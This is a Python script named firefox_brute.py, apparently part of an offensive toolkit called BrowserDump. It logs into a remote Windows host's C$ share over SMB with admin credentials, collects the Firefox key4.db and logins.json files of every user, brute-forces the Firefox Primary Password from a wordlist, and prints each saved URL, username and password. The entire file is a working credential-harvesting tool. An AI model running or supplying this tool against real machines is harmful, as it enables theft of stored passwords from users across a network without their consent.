#!/usr/bin/env python3
"""
BrowserDump -- firefox_brute.py

Download and decrypt Firefox passwords WITH Primary Password.
Supports offline wordlist bruteforce.

Usage:
  # Blobs mode (profile directory with key4.db and logins.json):
  python3 firefox_brute.py -d blobs_192.168.1.50/alice/mozila_firefox/xxxxxxx.default-release/ --master-password "masspass"
  python3 firefox_brute.py -d blobs_192.168.1.50/alice/mozila_firefox/xxxxxxx.default-release/ --wordlist wordlist.txt

  # SMB mode (download from host):
  python3 firefox_brute.py 192.168.1.50 -u admin -p 'Password123' --master-password "masspass"
  python3 firefox_brute.py 192.168.1.50 -u admin -p 'Password123' --wordlist /path/to/wordlist.txt

The script:
  1. Connects via SMB and downloads key4.db, logins.json from all
     Firefox profiles of all users.
  2. Uses the correct NSS algorithm:
     - global_salt 48 bytes -> SHA-384(salt+password) -> PBKDF2-SHA256
     - global_salt != 48 bytes -> SHA-1(salt+password) -> PBKDF2-SHA256 / 3DES
  3. Outputs: URL | Login | Password.

Firefox version compatibility:
  Firefox 32-57  : key3.db (DBM format)  -- NOT SUPPORTED (requires bsddb)
  Firefox 58-74  : key4.db, logins 3DES-CBC,    global_salt 20 bytes -> SHA-1
  Firefox 75-143 : key4.db, logins AES-256-CBC,  global_salt 20 bytes -> SHA-1
  Firefox 75+*   : key4.db, logins AES-256-CBC,  global_salt 48 bytes -> SHA-384
  Firefox 144+   : key4.db, logins AES-256-CBC,  global_salt 20/48 bytes (auto-select)
  * 48-byte length depends on when the profile was created, not strictly on version.

Hash selection algorithm (NSS sftkpwd.c):
  len(global_salt) == 48  ->  SHA-384(global_salt + password)  ->  PBKDF2-SHA256
  otherwise               ->  SHA-1(global_salt + password)    ->  PBKDF2-SHA256 / 3DES-HMAC-SHA1
"""
import argparse
import json
import ntpath
import sqlite3
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from lib.nss import (
    CKA_ID, nss_intermediate_key, decrypt_moz_3des, decrypt_pbe_block,
    parse_encrypted_field, extract_nss_keys, verify_primary_password,
    decrypt_nss_field, password_variants,
)

try:
    from impacket.smbconnection import SMBConnection
except ImportError:
    print("impacket required: pip install impacket", file=sys.stderr)
    sys.exit(1)

SHARE = "C$"
FIREFOX_PROFILES = "Users\\{}\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles"
SKIP_USERS = {".", "..", "All Users", "Default", "Default User", "Public"}


# --- SMB utilities ----------------------------------------------------------------

def smb_connect(host, user, password, domain=""):
    """Establish an SMB connection and authenticate."""
    conn = SMBConnection(host, host, None)
    conn.login(user, password, domain)
    return conn


def smb_list(conn, path):
    """List directory entries via SMB, excluding '.' and '..'."""
    p = ntpath.normpath(path)
    if not p.endswith("*"):
        p = ntpath.join(p, "*")
    try:
        return [e for e in conn.listPath(SHARE, p) if e.get_longname() not in (".", "..")]
    except Exception:
        return []


def smb_download(conn, remote_path):
    """Download a file into memory via SMB. Returns bytes or None on failure."""
    data = []
    try:
        conn.getFile(SHARE, remote_path, lambda d: data.append(d))
        return b"".join(data)
    except Exception:
        return None


# --- Firefox profile discovery ----------------------------------------------------

def discover_firefox_profiles(conn):
    """Return list of (user, profile_id, smb_base_path) for all Firefox profiles on the host."""
    profiles = []
    for user_entry in smb_list(conn, "Users"):
        if not user_entry.is_directory():
            continue
        user = user_entry.get_longname()
        if user in SKIP_USERS or user.startswith("."):
            continue
        base = FIREFOX_PROFILES.format(user)
        for pd in smb_list(conn, base):
            if pd.is_directory():
                profiles.append((user, pd.get_longname(), ntpath.join(base, pd.get_longname())))
    return profiles


# --- NSS decryption (using lib/nss.py) --------------------------------------------

def _extract_nss_key_from_bytes(key4_bytes: bytes, master_password: bytes):
    """Extract the login decryption key from key4.db bytes.

    Writes key4_bytes to a temporary file, then delegates to
    lib.nss.extract_nss_keys which works on file paths.

    Returns (key_bytes, algo_str) or (None, None).
    """
    with tempfile.NamedTemporaryFile(suffix=".db", delete=False) as tmp:
        tmp_path = tmp.name
        tmp.write(key4_bytes)
    try:
        keys_3des, keys_aes, algo = extract_nss_keys(Path(tmp_path), master_password)
        if keys_3des:
            return keys_3des[0], algo
        if keys_aes:
            return keys_aes[0], algo
        return None, None
    finally:
        Path(tmp_path).unlink(missing_ok=True)


def decrypt_logins(logins_bytes: bytes, key: bytes):
    """Decrypt all logins from logins.json bytes. Returns list of (url, login, password)."""
    data = json.loads(logins_bytes.decode("utf-8"))
    results = []
    for entry in data.get("logins", []):
        try:
            login = decrypt_nss_field(entry["encryptedUsername"], key)
            pwd = decrypt_nss_field(entry["encryptedPassword"], key)
            results.append((entry.get("hostname", ""), login, pwd))
        except Exception:
            continue
    return results


# --- Password bruteforce ----------------------------------------------------------

def bruteforce_primary_password(key4_bytes: bytes, logins_bytes: bytes, candidates):
    """
    Try passwords from candidates (iterable of bytes).
    Returns (password_found, logins_list) or (None, []).
    """
    for pwd in candidates:
        if verify_primary_password(key4_bytes, pwd):
            key, algo = _extract_nss_key_from_bytes(key4_bytes, pwd)
            if key:
                logins = decrypt_logins(logins_bytes, key)
                return pwd, logins
    return None, []


# --- Core logic -------------------------------------------------------------------

def _process_profile_bruteforce(key4_raw: bytes, logins_raw: bytes, args, profile_label: str = "blob") -> bool:
    """
    Common logic: show salt info, build candidates, bruteforce, display logins.
    Returns True if the password was found.
    """
    with tempfile.NamedTemporaryFile(suffix=".db", delete=False) as tmp:
        tmp.write(key4_raw)
        tmp_path = tmp.name
    gs_row = sqlite3.connect(tmp_path).execute("SELECT item1 FROM metadata WHERE id='password'").fetchone()
    Path(tmp_path).unlink(missing_ok=True)
    if gs_row:
        gs_len = len(gs_row[0])
        hash_algo = "SHA-384" if gs_len == 48 else "SHA-1"
        print(f"  [*] global_salt: {gs_len} bytes -> algorithm: {hash_algo}")

    if args.master_password:
        candidates_list = [args.master_password.encode("utf-8")]
        print(f"  [*] Checking master password: '{args.master_password}'")
        found_pwd, logins = bruteforce_primary_password(key4_raw, logins_raw, candidates_list)
        if found_pwd is None:
            print(f"  [!] Master password not found / incorrect password.")
            return False
    else:
        # Wordlist mode: interactive output like yandex_extract
        wl_path = Path(args.wordlist)
        if not wl_path.exists():
            print(f"  [!] Wordlist file not found: {wl_path}", file=sys.stderr)
            return False
        total_lines = 0
        with open(wl_path, "r", encoding="utf-8", errors="replace") as f:
            for _ in f:
                total_lines += 1
                if total_lines > 10_000_000:
                    total_lines = None
                    break
        print("", file=sys.stderr)
        print("  [*] Brute-force: master password from wordlist", file=sys.stderr)
        print(f"      Wordlist: {wl_path}" + (f"  (candidates: {total_lines})" if total_lines else "  (counting skipped)"), file=sys.stderr)
        print("      Log:", file=sys.stderr)
        tried = 0
        found_pwd, logins = None, []
        with open(wl_path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                candidate = line.rstrip("\n").strip()
                if not candidate:
                    continue
                pwd = candidate.encode("utf-8")
                tried += 1
                show_candidate = candidate if len(candidate) <= 40 else candidate[:20] + "..." + candidate[-5:]
                if getattr(args, "verbose", False) or tried % 100 == 0 or tried <= 10:
                    if total_lines:
                        print(f"      [{tried:>7} / {total_lines}] trying: {show_candidate!r}", file=sys.stderr, flush=True)
                    else:
                        print(f"      [{tried:>7}] trying: {show_candidate!r}", file=sys.stderr, flush=True)
                if verify_primary_password(key4_raw, pwd):
                    key, _ = _extract_nss_key_from_bytes(key4_raw, pwd)
                    if key:
                        logins = decrypt_logins(logins_raw, key)
                    found_pwd = pwd
                    print("", file=sys.stderr)
                    print("      [OK] Match found!", file=sys.stderr)
                    print(f"      Password #{tried}: {candidate!r}", file=sys.stderr)
                    print("", file=sys.stderr)
                    break
        if found_pwd is None:
            print("", file=sys.stderr)
            print(f"      [FAIL] None of the {tried} passwords matched.", file=sys.stderr)
            return False

    print(f"  [+] Master password: '{found_pwd.decode()}'")
    if not logins:
        print(f"  [!] No saved logins found.")
        return True
    print(f"  [+] Decrypted logins: {len(logins)}\n")
    print(f"  {'URL':<40} {'Login':<25} {'Password'}")
    print(f"  {'-'*95}")
    for url, login, pwd in logins:
        print(f"  {url:<40} {login:<25} {pwd}")
    return True


def main():
    parser = argparse.ArgumentParser(
        description="BrowserDump -- Firefox password decryption WITH Primary Password (blobs or SMB)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("host", nargs="?", default=None,
                        help="IP or hostname (SMB). Omit when using -d")
    parser.add_argument("-d", "--profile-dir", dest="profile_dir",
                        help="Path to blobs profile directory (key4.db + logins.json)")
    parser.add_argument("-u", "--username", help="SMB username (SMB mode only)")
    parser.add_argument("-p", "--password", help="SMB password (SMB mode only)")
    parser.add_argument("--domain", default="", help="SMB domain (optional)")

    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--master-password", dest="master_password",
                       help="Firefox Primary Password")
    group.add_argument("--wordlist", dest="wordlist",
                       help="Password wordlist file (one per line)")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="With --wordlist, print every attempt (not just every 100th)")

    args = parser.parse_args()

    if args.profile_dir:
        # --- Blobs mode: local directory with key4.db and logins.json ---
        profile_dir = Path(args.profile_dir).resolve()
        if not profile_dir.is_dir():
            print(f"[!] Not a directory: {profile_dir}", file=sys.stderr)
            sys.exit(1)
        key4_path = profile_dir / "key4.db"
        logins_path = profile_dir / "logins.json"
        if not key4_path.exists():
            print(f"[!] key4.db not found in {profile_dir}", file=sys.stderr)
            sys.exit(1)
        if not logins_path.exists():
            print(f"[!] logins.json not found in {profile_dir}", file=sys.stderr)
            sys.exit(1)

        key4_raw = key4_path.read_bytes()
        logins_raw = logins_path.read_bytes()
        # Output in the same format as SMB mode
        print(f"\n[*] Blobs mode (local directory)")
        print(f"[*] Profiles found: 1")
        print(f"\n[*] Processing: {profile_dir.name}")
        print(f"  [+] key4.db: {len(key4_raw)} bytes | logins.json: {len(logins_raw)} bytes")
        found = _process_profile_bruteforce(key4_raw, logins_raw, args, str(profile_dir))
        print("\n[+] Done." if found else "\n[!] No passwords found.")
        return

    # --- SMB mode ---
    if not args.host or not args.username or not args.password:
        parser.error("In SMB mode, specify host, -u and -p. Or use -d for blobs directory.")

    print(f"\n[*] Connecting to {args.host} (SMB)...", flush=True)
    try:
        conn = smb_connect(args.host, args.username, args.password, args.domain)
    except Exception as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(1)
    print(f"[+] Connected: {args.username}@{args.host}")

    profiles = discover_firefox_profiles(conn)
    if not profiles:
        print("[!] No Firefox profiles found.", file=sys.stderr)
        sys.exit(1)

    print(f"[*] Firefox profiles found: {len(profiles)}")
    found_any = False
    for user, profile_id, base_path in profiles:
        print(f"\n[*] Processing: {user}\\{profile_id}")

        key4_raw   = smb_download(conn, ntpath.join(base_path, "key4.db"))
        logins_raw = smb_download(conn, ntpath.join(base_path, "logins.json"))

        if not key4_raw:
            key3_raw = smb_download(conn, ntpath.join(base_path, "key3.db"))
            if key3_raw:
                print(f"  [!] Found key3.db (Firefox < 58, DBM format) -- not supported.")
            else:
                print(f"  [!] Failed to download key4.db (browser open?)")
            continue
        if not logins_raw:
            print(f"  [!] logins.json not found")
            continue

        print(f"  [+] key4.db: {len(key4_raw)} bytes | logins.json: {len(logins_raw)} bytes")
        if _process_profile_bruteforce(key4_raw, logins_raw, args, f"{user}\\{profile_id}"):
            found_any = True

    conn.logoff()
    print("\n[+] Done." if found_any else "\n[!] No passwords found.")


if __name__ == "__main__":
    main()
